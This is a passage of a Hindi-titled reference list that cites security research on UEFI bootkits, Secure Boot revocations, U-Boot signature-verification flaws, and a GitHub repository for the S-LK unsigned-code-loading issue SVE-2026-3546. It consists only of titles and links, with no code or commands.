- [13] [BlackX: BlackLotus-जैसा UEFI bootkit](https://securelist.com/uefi-bootkit-blackx/121539/)
- [14] [Secure Boot में बदलावों के लिए Windows Boot Manager के रद्दीकरणों का प्रबंधन कैसे करें](https://support.microsoft.com/en-us/servicing/os/windows/2023/03/how-to-manage-the-windows-boot-manager-revocations-for-secure-boot-changes-associated-with-cve-2023)
- [15] [U-Boot पैच: बाहरी डेटा पढ़ने से पहले उसके आकार की सीमा तय करें](https://github.com/u-boot/u-boot/commit/8f71d7170f5c3abadee45683e35ae6d925b6d417)
- [16] [छिपे हुए beneFITs: U-Boot SPL में हस्ताक्षर सत्यापन को बायपास करना](https://www.binarly.io/blog/signature-verification-bypass-in-u-boot-spl)
- [17] [SVE-2026-3546: S-LK के लिए अहस्ताक्षरित कोड लोडिंग](https://github.com/Gabriel2392/SVE-2026-3546)
- [18] [S-LK प्लेटफ़ॉर्म ऑफ़सेट रिज़ॉल्वर](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/resolve.py)
- [19] [S-LK Odin लोडर और फ़्यूज़ ड्राइवर](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/flash_and_fuse.py)
- [20] [S-LK बूटलोडर और PIT हस्ताक्षर कार्यप्रवाह](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/sign_bl.py)
- [21] [S-LK लोडर पेलोड](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/loader/payload.c)
- [22] [S-LK लोडर बिल्ड स्क्रिप्ट](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/build_loader.sh)
